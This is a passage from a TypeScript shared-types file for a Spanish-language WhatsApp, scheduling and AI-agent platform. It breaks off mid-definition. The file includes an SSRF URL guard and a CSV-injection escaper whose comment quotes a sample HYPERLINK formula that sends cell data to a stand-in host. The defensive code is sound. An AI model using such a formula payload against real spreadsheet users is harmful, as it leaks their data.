/**
 * @conversia/types — Contratos compartidos de la plataforma.
 * Todo adaptador (agenda, IA, canal) implementa estas interfaces;
 * siempre existe un Mock para desarrollar sin credenciales.
 */
import { z } from "zod";
// Los extras de los jobs del embudo (M1) viven en su propio archivo, que se re-exporta al final.
// Se importan acá porque `CapiJob` —el contrato de la cola— los lleva.
import type { ExtrasDelEmbudo } from "./marketing-capi.js";

// ============================================================
// Contexto de tenant (viaja por API, colas y herramientas)
// ============================================================

export interface TenantContext {
  organizationId: string;
  clinicId?: string | null;
  userId?: string | null;
}

// ============================================================
// Contrato de agenda (sección 23 del brief)
// Implementaciones: MockSchedulingProvider, ClarivaSchedulingProvider,
// (futuras) DentalinkSchedulingProvider, GoogleCalendarSchedulingProvider.
// ============================================================

export interface SchedClinic {
  id: string;
  name: string;
  address?: string;
  timezone: string;
}

export interface SchedProfessional {
  id: string;
  name: string;
  specialty?: string;
  clinicIds?: string[];
}

export interface SchedService {
  id: string;
  name: string;
  durationMin: number;
  price?: number;
  currency?: string;
}

export interface SchedSlot {
  start: string; // ISO 8601 con zona horaria
  end: string;
  professionalId: string;
  clinicId: string;
  serviceId?: string;
}

export interface SchedPatient {
  externalId?: string;
  firstName: string;
  lastName?: string;
  phone: string;
  email?: string;
  documentId?: string;
}

export interface SchedAppointment {
  id: string; // id en el proveedor externo
  clinicId: string;
  clinicName?: string;
  professionalId: string;
  professionalName?: string;
  serviceId?: string;
  serviceName?: string;
  patient: SchedPatient;
  start: string;
  end: string;
  status: "pending" | "confirmed" | "cancelled" | "rescheduled" | "completed" | "no_show";
  notes?: string;
}

export interface AvailabilityQuery {
  clinicId?: string;
  professionalId?: string;
  serviceId?: string;
  from: string; // ISO date
  to: string; // ISO date
  /** Duración deseada de la cita (min): el proveedor calcula la grilla con este paso
   *  (los huecos de 15' entre citas aparecen; con paso 30 se perdían). Opcional. */
  durationMin?: number;
}

export interface CreateAppointmentInput {
  clinicId: string;
  professionalId: string;
  serviceId?: string;
  patient: SchedPatient;
  start: string;
  end: string;
  notes?: string;
}

/**
 * Interfaz estándar de proveedores de agenda. La IA NUNCA inventa
 * disponibilidad: siempre consulta getAvailableSlots y valida al reservar.
 */
export interface SchedulingProvider {
  readonly kind: string; // mock | clariva | dentalink | google_calendar
  getClinics(): Promise<SchedClinic[]>;
  getProfessionals(clinicId?: string): Promise<SchedProfessional[]>;
  getServices(clinicId?: string): Promise<SchedService[]>;
  getProfessionalServices(professionalId: string): Promise<SchedService[]>;
  getAvailableSlots(query: AvailabilityQuery): Promise<SchedSlot[]>;
  createAppointment(input: CreateAppointmentInput): Promise<SchedAppointment>;
  updateAppointment(id: string, changes: Partial<CreateAppointmentInput>): Promise<SchedAppointment>;
  cancelAppointment(id: string, reason?: string): Promise<SchedAppointment>;
  confirmAppointment(id: string): Promise<SchedAppointment>;
  getAppointment(id: string): Promise<SchedAppointment | null>;
  getPatientAppointments(phone: string): Promise<SchedAppointment[]>;
  /** Lista las citas del proveedor en un rango (para visualizar la agenda real en el panel). Opcional: no todos los proveedores lo exponen. */
  listAppointments?(query: AvailabilityQuery): Promise<SchedAppointment[]>;
  /** Marca la cita como "Notificado por WhatsApp" + registro en el historial del proveedor (sin pisar estados superiores). Opcional. */
  markNotified?(id: string, detalle?: string): Promise<void>;
  createOrUpdatePatient(patient: SchedPatient): Promise<SchedPatient>;
  markAttendance(id: string): Promise<void>;
  markNoShow(id: string): Promise<void>;
}

// ============================================================
// Contrato de canal (WhatsApp y futuros)
// ============================================================

export interface OutboundMessage {
  to: string; // teléfono E.164 sin '+' (formato Meta)
  type: "text" | "template" | "image" | "document" | "audio";
  text?: string;
  templateName?: string;
  templateLanguage?: string;
  templateParams?: string[];
  mediaUrl?: string;
  /** id de media ya subido a Meta (POST /{phone_number_id}/media) */
  mediaId?: string;
  /** nombre de archivo (documentos) */
  filename?: string;
}

// ============================================================
// Tiempo real (pub/sub Redis → SSE de la Bandeja)
// ============================================================

/** Canal Redis por tenant. TODO evento va aislado por organización. */
export function realtimeChannel(organizationId: string): string {
  return `rt:${organizationId}`;
}

export interface RealtimeEvent {
  type:
    | "message.created" // nuevo mensaje (cualquier dirección) en una conversación
    | "message.updated" // cambio de estado (sent/delivered/read/failed)
    | "conversation.updated" // asignación, etapa, cierre, agente, control IA…
    | "counters.dirty"; // los conteos del clasificador deben refrescarse
  conversationId?: string;
  data?: Record<string, unknown>;
  at: string; // ISO
}

export interface ChannelSendResult {
  externalId: string | null; // wamid
  raw?: unknown;
}

export interface ChannelSendOptions {
  /** Token por-canal (WABA del tenant). Sin él, el proveedor usa el global de la plataforma. */
  accessToken?: string | null;
}

/** Resultado de validar un token de envío contra el proveedor (chequeo activo de salud). */
export interface VerifyTokenResult {
  ok: boolean;
  /** Código de error de Meta si falló (190 = token inválido/revocado). */
  code?: number;
  detail?: string;
}

export interface ChannelProvider {
  readonly kind: string; // meta | mock
  send(phoneNumberId: string, message: OutboundMessage, options?: ChannelSendOptions): Promise<ChannelSendResult>;
  /**
   * Chequeo ACTIVO y barato del token (sin enviar nada): `GET /{phone_number_id}?fields=id`.
   * Permite detectar un token muerto SIN tráfico de por medio (ese era el hueco del incidente).
   */
  verifyToken(input: { phoneNumberId: string; accessToken: string | null }): Promise<VerifyTokenResult>;
}

/**
 * Cómo se conectó un canal de WhatsApp (se persiste en `channel_connection.config`):
 *  - "embedded_signup": número dedicado vía Embedded Signup clásico (registra el número).
 *  - "coexistence": el número que el cliente YA usa en su app WhatsApp Business, conectado
 *    por código/QR; NO se registra (ya está activo) y los mensajes que el dueño envía a
 *    mano desde su app llegan por el webhook `smb_message_echoes` (marcados origin:"app").
 */
export type ChannelConnectionMode = "embedded_signup" | "coexistence";

/** Mensaje entrante normalizado (independiente del proveedor). */
export interface InboundMessage {
  channelType: "WHATSAPP_CLOUD" | "MOCK";
  phoneNumberId: string; // identifica tenant + número receptor
  externalId: string; // wamid — clave de idempotencia
  from: string; // wa_id del contacto
  profileName?: string;
  type: "text" | "image" | "audio" | "document" | "video" | "location" | "contacts" | "sticker" | "reaction" | "interactive" | "unknown";
  text?: string;
  payload?: unknown; // contenido crudo del canal
  timestamp: number; // epoch seconds
}

// ============================================================
// Contrato de proveedor de IA (sección 39)
// ============================================================

export interface AIToolSpec {
  name: string;
  description: string;
  inputJsonSchema: Record<string, unknown>;
}

export type AIChatRole = "user" | "assistant";

/** Imagen adjunta a un mensaje (visión): base64 + mime, para modelos multimodales. */
export interface AIImageBlock {
  mimeType: string;
  dataBase64: string;
}

export interface AIChatMessage {
  role: AIChatRole;
  content: string;
  /** Imágenes que el modelo debe "ver" junto al texto (opcional). */
  images?: AIImageBlock[];
}

export interface AIToolCall {
  id: string;
  name: string;
  input: unknown;
}

export interface AIToolResult {
  toolCallId: string;
  content: string;
  isError?: boolean;
}

export interface AIChatRequest {
  model: string;
  system: string;
  messages: AIChatMessage[];
  tools?: AIToolSpec[];
  maxTokens?: number;
  /** Historial de tool-use del turno actual (loop de herramientas). */
  toolTranscript?: Array<
    | { kind: "assistant_tool_calls"; text?: string; calls: AIToolCall[] }
    | { kind: "tool_results"; results: AIToolResult[] }
  >;
}

export interface AIUsage {
  inputTokens: number;
  outputTokens: number;
  costUsd: number;
}

export interface AIChatResponse {
  text: string | null;
  toolCalls: AIToolCall[];
  stopReason: "end_turn" | "tool_use" | "max_tokens" | "refusal" | "other";
  usage: AIUsage;
  latencyMs: number;
  /**
   * Modelo que REALMENTE respondió y proveedor que lo atendió. Pueden diferir del `model`
   * pedido: el router cae a un modelo compatible del proveedor disponible (SAFE_MODEL) y la
   * capa resiliente cae a `fallbackModel`. Quien registra el costo DEBE guardar este modelo,
   * no el configurado, o la etiqueta no calza con el costo (ai_requests, Créditos IA).
   */
  model?: string;
  provider?: string;
}

export interface AIProvider {
  readonly kind: string; // anthropic | mock | (futuros: openai, google, local)
  chat(req: AIChatRequest): Promise<AIChatResponse>;
  embed(texts: string[], model?: string): Promise<{ vectors: number[][]; usage: AIUsage }>;
}

// ============================================================
// Contrato de herramientas de agentes (sección 29)
// Entrada validada con zod server-side; el tenant y los permisos se
// verifican en el contexto ANTES de ejecutar. La IA no toca la BD.
// ============================================================

export interface ToolContext extends TenantContext {
  conversationId?: string;
  contactId?: string;
  agentId?: string;
  /** Nombre visible del agente (para firmar notas: "Agendado por TuBot · Agente X"). */
  agentName?: string;
  /** Nombre de la marca del tenant (brandOf), para firmas/textos visibles. Default TuBot. */
  brandName?: string;
  agentVersionId?: string;
  workflowRunId?: string;
  /**
   * MODO DUEÑO (F8): true cuando el CONTACTO de la conversación es un usuario del tenant
   * con rol admin/owner (teléfono verificado). Habilita las tools de administración de
   * agenda (ownerOnly). Default/undefined = cliente final (jamás ve esas tools).
   */
  ownerContext?: boolean;
  /** Último mensaje del paciente (texto). Lo usan tools que necesitan el intent crudo —p. ej.
   * getAvailability extrae de aquí los DÍAS DE LA SEMANA pedidos (jueves/viernes) sin depender
   * de que el modelo los pase ni calcule la fecha (gpt-4o-mini erraba la fecha). */
  lastUserText?: string;
  /** Dependencias inyectadas por el runtime (BD, agenda, canal, colas). */
  services: Record<string, unknown>;
}

export interface ToolDefinition<I = unknown, O = unknown> {
  name: string;
  description: string;
  inputSchema: z.ZodType<I>;
  /** Permiso requerido, verificado contra la config del agente/tenant. */
  scope?: string;
  /** Tool de ADMINISTRACIÓN solo para el dueño (F8): no se expone ni ejecuta si el
   *  contexto no es ownerContext. Doble cerrojo (specs + runtime). */
  ownerOnly?: boolean;
  /** Si la acción requiere aprobación humana según configuración. */
  requiresApproval?: (ctx: ToolContext, input: I) => boolean;
  execute(ctx: ToolContext, input: I): Promise<O>;
}

// ============================================================
// Workflows (secciones 15–21). El editor visual serializa este grafo.
// ============================================================

export const TRIGGER_TYPES = [
  "message_received",
  "conversation_started",
  "keyword",
  "intent_detected",
  "tag_added",
  "lead_status_changed",
  "lead_created",
  "appointment_created",
  "appointment_confirmed",
  "appointment_cancelled",
  "appointment_upcoming",
  "no_show",
  "treatment_pending",
  "no_reply_timeout",
  "webhook_received",
  "scheduled",
  "manual",
  "human_handoff",
  "conversation_closed",
  "click_to_chat",
  "appointment_rescheduled",
  "missed_call",
  "tiktok_ad",
  "link_scan",
] as const;
export type TriggerType = (typeof TRIGGER_TYPES)[number];

// Tipos de nodo IMPLEMENTADOS por el motor y ofrecidos en el editor. Se removieron
// 12 nombres reservados sin ejecutor (2026-08-12) para no dejar zona gris: si
// alguno vale la pena, se re-agrega con ejecutor + tarjeta juntos.
export const NODE_TYPES = [
  // Mensajería
  "send_text",
  "send_template",
  "wait_reply",
  // IA
  "run_agent",
  "switch_agent",
  "ai_objective",
  // Contactos y leads
  "update_contact",
  "update_lead_status",
  "add_tag",
  "remove_tag",
  "assign_user",
  "assign_team",
  // Conversación
  "close_conversation",
  "pause_ai",
  "resume_ai",
  "transfer_human",
  "add_note",
  "open_conversation",
  // Control de flujo
  "wait",
  "condition",
  "stop",
  "start_workflow",
  "goto",
  "business_hours",
  // Integraciones
  "call_api",
  "send_internal_email",
  "google_sheets_append",
  // Marketing
  "send_capi",
  "send_ga4_event",
  "send_tiktok_event",
] as const;
export type NodeType = (typeof NODE_TYPES)[number];

export const workflowNodeSchema = z.object({
  id: z.string().min(1),
  type: z.enum(NODE_TYPES),
  name: z.string().optional(),
  config: z.record(z.unknown()).default({}),
  /** posición en el editor visual */
  position: z.object({ x: z.number(), y: z.number() }).optional(),
});
export type WorkflowNode = z.infer<typeof workflowNodeSchema>;

export const workflowEdgeSchema = z.object({
  from: z.string(),
  to: z.string(),
  /** rama condicional: "true" | "false" | valor de branch */
  when: z.string().optional(),
});
export type WorkflowEdge = z.infer<typeof workflowEdgeSchema>;

export const workflowDefinitionSchema = z.object({
  trigger: z.object({
    type: z.enum(TRIGGER_TYPES),
    config: z.record(z.unknown()).default({}),
  }),
  variables: z.record(z.unknown()).default({}),
  nodes: z.array(workflowNodeSchema).min(1),
  edges: z.array(workflowEdgeSchema).default([]),
});
export type WorkflowDefinition = z.infer<typeof workflowDefinitionSchema>;

/** Evento interno que puede disparar workflows / reanudar esperas. */
export interface PlatformEvent {
  organizationId: string;
  type: TriggerType | string;
  conversationId?: string;
  contactId?: string;
  clinicId?: string;
  data?: Record<string, unknown>;
  occurredAt: string;
}

// ============================================================
// Colas (BullMQ) — todo job lleva tenant obligatorio
// ============================================================

export const QUEUE_NAMES = {
  inbound: "inbound-messages",
  outbound: "outbound-messages",
  orchestrate: "orchestrate",
  workflow: "workflow-steps",
  events: "platform-events",
  webhooks: "webhook-deliveries",
  capi: "capi-events",
  imports: "contact-imports",
  emails: "tenant-emails",
  sync: "integration-sync",
  notifications: "notifications",
  whatsappEscalation: "whatsapp-escalation",
  agentTurn: "agent-turn",
  messageImports: "message-imports",
  broadcast: "broadcast-send",
} as const;

/**
 * Proveedores de IA que el worker vigila por DEGRADACIÓN silenciosa del router: si la
 * llave del proveedor esperado muere, el router responde con el otro (gpt-* → Haiku) y
 * nadie se entera. El worker marca `conversia:ai:degraded:<provider>` en Redis y la API
 * lo lee en /health/status (503 → alerta al teléfono). Clave compartida para que el
 * productor (worker) y el lector (api) usen EXACTAMENTE la misma cadena.
 */
export const AI_DEGRADED_PROVIDERS = ["openai", "anthropic"] as const;
export type AiDegradedProvider = (typeof AI_DEGRADED_PROVIDERS)[number];
export function aiDegradedRedisKey(provider: string): string {
  return `conversia:ai:degraded:${provider}`;
}

/**
 * VIGILANTE V1 (ADR-26) — contadores por HORA que no viven en ninguna tabla: los 5xx que devuelve
 * la API (los cuenta su filtro de excepciones) y los jobs que fallan del todo (los cuenta el
 * worker). El worker los vuelca cada 5 min en `ops_metrics_hourly`. La hora va en UTC y truncada
 * (`2026-12-18T14`); productor y lector usan estas funciones para no escribir dos cadenas.
 */
export const OPS_COUNTER_TTL_SECONDS = 3 * 86_400;
export function opsHourStamp(at: Date): string {
  return at.toISOString().slice(0, 13);
}
export function api5xxRedisKey(at: Date): string {
  return `conversia:api:5xx:${opsHourStamp(at)}`;
}
/** Hash por cola: campo = nombre de la cola, valor = jobs que agotaron sus intentos en esa hora. */
export function jobsFailedRedisKey(at: Date): string {
  return `conversia:jobs:failed:${opsHourStamp(at)}`;
}
/** Última pasada de la consolidación (`{ ts, horas, orgs, inbound, ms }`): la pantalla avisa si se atrasa. */
export const OPS_METRICS_LAST_KEY = "conversia:ops-metrics:ultima";
/**
 * Gasto de IA del VIGILANTE del día (UTC), en dólares: lo suman el juez (V2), el canario por tenant y
 * la batería del vendedor (V3), en el worker y en la API. Es de la plataforma, nunca de un tenant, y
 * tiene tope diario (`VIGILANTE_IA_TOPE_USD`).
 */
export function vigilanteGastoKey(at: Date): string {
  return `conversia:vigilante:ia-usd:${at.toISOString().slice(0, 10)}`;
}

/** Fila del export de MENSAJES de Respond.io (histórico, ya parseada). */
export interface MessageImportRow {
  dateTime: string; // "2026-08-18 21:05:56" en America/Santiago
  senderType: string; // contact | ai_agent | workflow | user | echo
  contactId: string; // id de Respond.io (cruza con el campo id_respond_io)
  messageId: string; // → externalId (idempotencia)
  contentType: string; // text | attachment | sticker | ...
  messageType: string; // incoming | outgoing
  content: string; // JSON crudo
  channelId: string;
}

/** Import de historial de mensajes en 2.º plano (escritura pura, sin triggers). */
export interface MessageImportJob {
  organizationId: string;
  userId: string;
  rows: MessageImportRow[];
}

export interface MessageImportResult {
  imported: number;
  skippedDuplicate: number;
  skippedNoContact: number;
  conversationsCreated: number;
  errors: { row: number; reason: string }[];
}

/** Correr un turno del agente de IA para una conversación (sin mensaje entrante nuevo). */
export interface AgentTurnJob {
  organizationId: string;
  conversationId: string;
}

/** Reintento de una ejecución de flujo fallida, desde el paso que falló. */
export interface WorkflowRetryJob {
  organizationId: string;
  runId: string;
}

/** Trabajos de sincronización hacia integraciones externas (GA4, Calendar, Sheets, HubSpot). */
export interface SyncJob {
  organizationId: string;
  kind: "ga4_event" | "tiktok_event" | "calendar_sync" | "calendar_pull" | "sheets_append" | "hubspot_contact" | "export_data" | "meta_ads_sync" | "catalog_sync" | "catalog_embed" | "whatsapp_token_health";
  payload: Record<string, unknown>;
}

/** Correo interno del tenant (equipo — nunca masivo a pacientes). */
export interface EmailJob {
  organizationId: string;
  kind: "workflow" | "escalation" | "daily_summary" | "alert" | "test";
  to: string[];
  subject: string;
  html: string;
  /** Escalamiento: solo se envía si el handoff sigue pendiente al vencer el plazo. */
  handoffId?: string;
}

/**
 * Campos de la plataforma disponibles como variables de plantillas de WhatsApp.
 * Meta solo acepta {{1}},{{2}}… — el panel muestra estos campos con nombre, los
 * convierte a numéricas al crear y el mapeo (posición → campo) se persiste en el
 * config del canal para resolver los valores reales al enviar.
 * `sample` es el valor de ejemplo que se manda a Meta en la revisión (genérico,
 * jamás datos de un cliente).
 */
export const TEMPLATE_FIELDS = [
  { id: "contact.firstName", label: "Nombre del contacto", sample: "María" },
  { id: "contact.lastName", label: "Apellido del contacto", sample: "Pérez" },
  { id: "contact.fullName", label: "Nombre completo", sample: "María Pérez" },
  { id: "contact.phone", label: "Teléfono del contacto", sample: "+56 9 1234 5678" },
  { id: "appointment.date", label: "Fecha de la cita", sample: "martes 5 de agosto" },
  { id: "appointment.time", label: "Hora de la cita", sample: "15:30" },
  { id: "appointment.service", label: "Servicio de la cita", sample: "Control dental" },
  { id: "appointment.professional", label: "Profesional de la cita", sample: "Dra. Soto" },
  { id: "organization.name", label: "Nombre del negocio", sample: "Clínica Sonrisa" },
] as const;
export type TemplateFieldId = (typeof TEMPLATE_FIELDS)[number]["id"];
export const TEMPLATE_FIELD_IDS = TEMPLATE_FIELDS.map((f) => f.id) as [TemplateFieldId, ...TemplateFieldId[]];

/** Eventos públicos que Conversia emite hacia webhooks salientes y CAPI. */
export const PLATFORM_PUBLIC_EVENTS = [
  "conversation.started",
  "conversation.closed",
  "message.received",
  "message.sent",
  "lead.created",
  "lead.status_changed",
  "tag.added",
  "appointment.created",
  "appointment.updated",
  "appointment.cancelled",
  "human_handoff.requested",
  "workflow.started",
  "workflow.completed",
  "workflow.failed",
  "agent.changed",
] as const;
export type PlatformPublicEvent = (typeof PLATFORM_PUBLIC_EVENTS)[number];

export interface WebhookDeliveryJob {
  organizationId: string;
  deliveryId: string;
}

// ============================================================
// Guard SSRF para URLs configurables por tenants (webhooks, APIs).
// v1: bloquea esquemas no-HTTP, IPs privadas/loopback literales y hosts
// internos. Limitación documentada: sin re-resolución DNS al enviar.
// ============================================================

const PRIVATE_V4 = [/^10\./, /^127\./, /^169\.254\./, /^172\.(1[6-9]|2\d|3[01])\./, /^192\.168\./, /^0\./];

export function validateOutboundUrl(
  raw: string,
  opts: { allowLocalhost?: boolean } = {},
): { ok: true } | { ok: false; reason: string } {
  let url: URL;
  try {
    url = new URL(raw);
  } catch {
    return { ok: false, reason: "URL inválida" };
  }
  const host = url.hostname.toLowerCase();
  const isLocalhost = host === "localhost" || host === "127.0.0.1" || host === "::1" || host === "[::1]";

  if (url.protocol !== "https:" && url.protocol !== "http:") {
    return { ok: false, reason: "Solo se permiten URLs http(s)" };
  }
  if (url.protocol === "http:" && !(isLocalhost && opts.allowLocalhost)) {
    return { ok: false, reason: "La URL debe usar https" };
  }
  if (isLocalhost && !opts.allowLocalhost) {
    return { ok: false, reason: "No se permiten direcciones locales" };
  }
  if (url.username || url.password) {
    return { ok: false, reason: "No se permiten credenciales en la URL" };
  }
  if (PRIVATE_V4.some((re) => re.test(host))) {
    return { ok: false, reason: "No se permiten IPs privadas" };
  }
  if (host.endsWith(".internal") || host.endsWith(".local")) {
    return { ok: false, reason: "No se permiten hosts internos" };
  }
  if (/^\[?f[cd][0-9a-f]{2}:/i.test(host) || /^\[?fe80:/i.test(host)) {
    return { ok: false, reason: "No se permiten IPs privadas IPv6" };
  }
  return { ok: true };
}

// ============================================================
// §10.5 — CSV seguro (una sola implementación para TODOS los exportadores).
// ============================================================

/**
 * Celda de CSV: escapa comillas/separadores Y neutraliza las FÓRMULAS.
 *
 * Excel y Google Sheets interpretan como fórmula cualquier celda que empiece con
 * `=`, `+`, `-`, `@`, tabulador o retorno de carro. Y lo que va en estos exports son
 * nombres, mensajes y notas que escribieron CONTACTOS: gente de fuera. Un contacto
 * llamado `=HYPERLINK("http://malo/?"&A1,"Haz clic")` se convierte en un enlace vivo —
 * o algo peor— al abrir el archivo en el computador del dueño. Es "CSV injection".
 *
 * La neutralización estándar es prefijar una comilla simple: Excel la muestra como texto
 * y no evalúa nada. Se prefija ANTES de escapar, y el valor queda entre comillas para que
 * la propia comilla simple no confunda al lector de CSV.
 *
 * Antes había CUATRO copias de este escape (informes, contactos, caja y exports del
 * worker) y ninguna hacía esto. Vive acá para que agregar un exportador nuevo no sea otra
 * oportunidad de olvidarlo.
 */
export function csvCell(value: unknown): string {
  const s = value === null || value === undefined ? "" : String(value);
  if (s === "") return "";
  // Tab y CR también disparan la interpretación; y un espacio delante no protege.
  const peligroso = /^[=+\-@\t\r]/.test(s);
  const base = peligroso ? `'${s}` : s;
  return peligroso || /[",;\n\r\t]/.test(base) ? `"${base.replace(/"/g, '""')}"` : base;
}

/** Arma un CSV completo con `csvCell` en cada celda. */
export function toCsvRows(headers: string[], rows: unknown[][]): string {
  return [headers.map(csvCell).join(","), ...rows.map((r) => r.map(csvCell).join(","))].join("\n");
}

export interface CapiJob {
  organizationId: string;
  /** evento origen, p.ej. "lead.status_changed:agenda" o "lead.created" */
  source: string;
  contactPhone?: string | null;
  leadId?: string | null;
  test?: boolean;
  occurredAt: string;
  /** Evento DIRECTO (nodo de workflow "Enviar evento CAPI"): si viene, se envía
   *  este event_name sin depender de las reglas source→dest del tenant. */
  eventName?: string;
  value?: number | null;
  currency?: string | null;
  /** click id del anuncio Click-to-WhatsApp (atribución del conversion). */
  ctwaClid?: string | null;
  /** El worker resuelve teléfono/email/leadgen_id del contacto (mejor match). */
  contactId?: string | null;
  /** leadgen_id de Meta Lead Ads → user_data.lead_id (integración CRM). */
  leadgenId?: string | null;
  /**
   * M1 — atribución y contexto de un job del embudo (`funnel:*`). Solo los usa el camino de la
   * PLATAFORMA: el CAPI por tenant los ignora.
   */
  extras?: ExtrasDelEmbudo | null;
}

export interface InboundJob {
  raw: unknown; // payload completo del webhook (se resuelve tenant por phone_number_id)
  receivedAt: string;
  /**
   * true SOLO cuando el job fue encolado por un endpoint interno autenticado
   * (p.ej. lead de prueba). Los webhooks públicos JAMÁS lo setean — habilita
   * campos de confianza como organization_hint.
   */
  internal?: boolean;
}

export interface OutboundJob {
  organizationId: string;
  conversationId: string;
  messageId: string; // mensaje ya persistido con status PENDING
}

export interface EventJob extends PlatformEvent {}

/** Fila de import CSV de contactos (ya mapeada a campos destino). */
export interface ContactImportRow {
  firstName?: string;
  lastName?: string;
  phone?: string;
  email?: string;
  country?: string;
  locale?: string;
  /** etiquetas separadas por coma o | */
  tags?: string;
  /** etapa del ciclo de vida (code o nombre) */
  stage?: string;
  /** grupos separados por coma o | (se crean si no existen) */
  group?: string;
  /** campos personalizados del tenant: key → valor */
  custom?: Record<string, string>;
}

/** Import CSV en 2.º plano: la API valida y encola; el worker procesa por lotes. */
export interface ContactImportJob {
  organizationId: string;
  /** usuario que inició el import (para el audit log) */
  userId: string;
  rows: ContactImportRow[];
  updateExisting: boolean;
  /** grupo al que asignar TODAS las filas importadas (opcional) */
  groupId?: string;
}

/** Progreso/resultado del import (job.progress / job.returnvalue). */
export interface ContactImportProgress {
  processed: number;
  total: number;
}
export interface ContactImportResult {
  created: number;
  updated: number;
  skipped: number;
  errors: { row: number; reason: string }[];
}

/** Difusión encolada: el worker resuelve los destinatarios pendientes y encola un
 *  envío de plantilla por cada uno (que pasa por la cadena de gating habitual). */
export interface BroadcastJob {
  organizationId: string;
  broadcastId: string;
}

// ============================================================
// Roles/permisos por defecto
// ============================================================

export const PERMISSIONS_WILDCARD = "*";

export function hasPermission(perms: string[], required: string): boolean {
  if (perms.includes(PERMISSIONS_WILDCARD)) return true;
  if (perms.includes(required)) return true;
  const [mod] = required.split(":");
  return perms.includes(`${mod}:*`);
}

/** Roles del sistema creados para cada organización nueva (configurables después). */
export const DEFAULT_ROLES = [
  { code: "owner", name: "Propietario", permissions: ["*"] },
  { code: "admin", name: "Administrador", permissions: ["*"] },
  {
    code: "supervisor",
    name: "Supervisor",
    permissions: ["inbox:*", "contacts:*", "leads:*", "reports:read", "agents:read", "workflows:read", "cash:manage"],
  },
  {
    code: "operator",
    name: "Operador",
    permissions: ["inbox:read", "inbox:write", "contacts:read", "contacts:write", "leads:read", "leads:write", "cash:manage"],
  },
  { code: "viewer", name: "Solo lectura", permissions: ["inbox:read", "contacts:read", "leads:read", "reports:read", "cash:report"] },
] as const;

// ============================================================
// Catálogo de permisos (fuente única para el backend y la UI de roles)
// ============================================================

export interface PermissionActionDef {
  key: string; // "modulo:accion"
  label: string;
}
export interface PermissionModuleDef {
  module: string;
  label: string;
  description: string;
  actions: PermissionActionDef[];
}

/**
 * Permisos que un tenant puede asignar a sus roles/usuarios. `read` = ver,
 * `write` = crear/editar/eliminar dentro del módulo. Los roles "owner"/"admin"
 * llevan "*" (todo) y no se editan aquí.
 */
export const PERMISSION_CATALOG: PermissionModuleDef[] = [
  {
    module: "inbox",
    label: "Bandeja de conversaciones",
    description: "Atender y responder mensajes de los clientes.",
    actions: [
      { key: "inbox:read", label: "Ver conversaciones" },
      { key: "inbox:write", label: "Responder y gestionar conversaciones" },
    ],
  },
  {
    module: "contacts",
    label: "Contactos",
    description: "Directorio de personas que escriben.",
    actions: [
      { key: "contacts:read", label: "Ver contactos" },
      { key: "contacts:write", label: "Crear y editar contactos" },
    ],
  },
  {
    module: "leads",
    label: "Leads / CRM",
    description: "Seguimiento de oportunidades de venta.",
    actions: [
      { key: "leads:read", label: "Ver leads" },
      { key: "leads:write", label: "Gestionar leads y su estado" },
    ],
  },
  {
    module: "agents",
    label: "Agentes de IA",
    description: "Configurar los asistentes que responden solos.",
    actions: [
      { key: "agents:read", label: "Ver agentes" },
      { key: "agents:write", label: "Crear, editar y publicar agentes" },
    ],
  },
  {
    module: "workflows",
    label: "Flujos / automatizaciones",
    description: "Reglas y secuencias automáticas.",
    actions: [
      { key: "workflows:read", label: "Ver flujos" },
      { key: "workflows:write", label: "Crear y editar flujos" },
    ],
  },
  {
    module: "channels",
    label: "Canales (WhatsApp…)",
    description: "Conexión de números y canales de mensajería.",
    actions: [
      { key: "channels:read", label: "Ver canales" },
      { key: "channels:write", label: "Conectar y configurar canales" },
    ],
  },
  {
    module: "integrations",
    label: "Integraciones",
    description: "Conexiones con sistemas externos.",
    actions: [
      { key: "integrations:read", label: "Ver integraciones" },
      { key: "integrations:write", label: "Configurar integraciones" },
    ],
  },
  {
    module: "reports",
    label: "Reportes",
    description: "Métricas de atención, conversión y costos.",
    actions: [{ key: "reports:read", label: "Ver reportes" }],
  },
  {
    module: "users",
    label: "Usuarios y equipos",
    description: "Quién entra al panel, con qué rol.",
    actions: [
      { key: "users:read", label: "Ver usuarios y roles" },
      { key: "users:write", label: "Invitar usuarios y gestionar roles" },
    ],
  },
  {
    module: "billing",
    label: "Plan y facturación",
    description: "Plan contratado, facturas y pagos.",
    actions: [
      { key: "billing:read", label: "Ver plan y facturas" },
      { key: "billing:write", label: "Cambiar de plan y pagar" },
    ],
  },
];

const CATALOG_MODULES = new Set(PERMISSION_CATALOG.map((m) => m.module));

/** Todas las claves de permiso asignables (planas). */
export const ALL_PERMISSIONS: string[] = PERMISSION_CATALOG.flatMap((m) => m.actions.map((a) => a.key));

/** Valida que un permiso sea asignable: clave del catálogo o comodín de módulo "mod:*". */
export function isAssignablePermission(p: string): boolean {
  if (ALL_PERMISSIONS.includes(p)) return true;
  if (p.endsWith(":*")) return CATALOG_MODULES.has(p.slice(0, -2));
  return false;
}

/**
 * Etapas estándar del ciclo de vida para organizaciones NUEVAS (estilo
 * Respond.io). Cada tenant puede renombrarlas, cambiar emoji/categoría y
 * agregar las suyas desde la Bandeja; los códigos quedan estables para los
 * workflows. "schedule" (Reserva) es el estándar de la etapa de agenda.
 */
export const DEFAULT_LEAD_STATUSES = [
  { code: "new_lead", name: "Nuevo lead", emoji: "🆕", category: "OPEN", order: 0 },
  { code: "hot_lead", name: "Lead caliente", emoji: "🔥", category: "OPEN", order: 1 },
  { code: "schedule", name: "Reserva", emoji: "📅", category: "OPEN", order: 2 },
  { code: "customer", name: "Cliente", emoji: "🤩", category: "WON", order: 3 },
  { code: "cold_lead", name: "Lead frío", emoji: "🧊", category: "LOST", order: 4 },
  { code: "no_contactar", name: "No contactar", emoji: "🚫", category: "FROZEN", order: 5 },
] as const;

// ============================================================
// Copiloto de montaje — protocolo de ACCIONES (COP Etapa 1)
// ============================================================

/**
 * Lo que el copiloto puede pedirle a la interfaz además de hablar. Hasta la Etapa 1 el
 * asistente solo devolvía texto: para que el dueño hiciera algo tenía que leer "anda a
 * Canales y toca Conectar", buscarlo y acertar. Con esto el copiloto NAVEGA, RESALTA y
 * entrega BOTONES, que es la diferencia entre un chat que explica y uno que acompaña.
 *
 * Reglas del protocolo (las impone el servidor en `apps/api/src/assistant/actions.ts`,
 * no la buena voluntad del modelo):
 * - `navigate` solo a rutas que EXISTEN en conversia-web (lista blanca verificada contra
 *   el árbol real de páginas), para que el copiloto no pueda mandar a un 404.
 * - `highlight` solo a elementos marcados con `data-copilot="<id>"`, que son contrato.
 * - `button` es la ÚNICA vía para pagar o conectar WhatsApp: esas dos cosas exigen un
 *   clic del dueño (el navegador bloquea el popup de Meta si no viene de un clic, y
 *   cobrar sin que lo toque él no se hace).
 */
export type AssistantAction =
  /** Lleva al cliente a una pantalla del panel. La UI la ejecuta sola. */
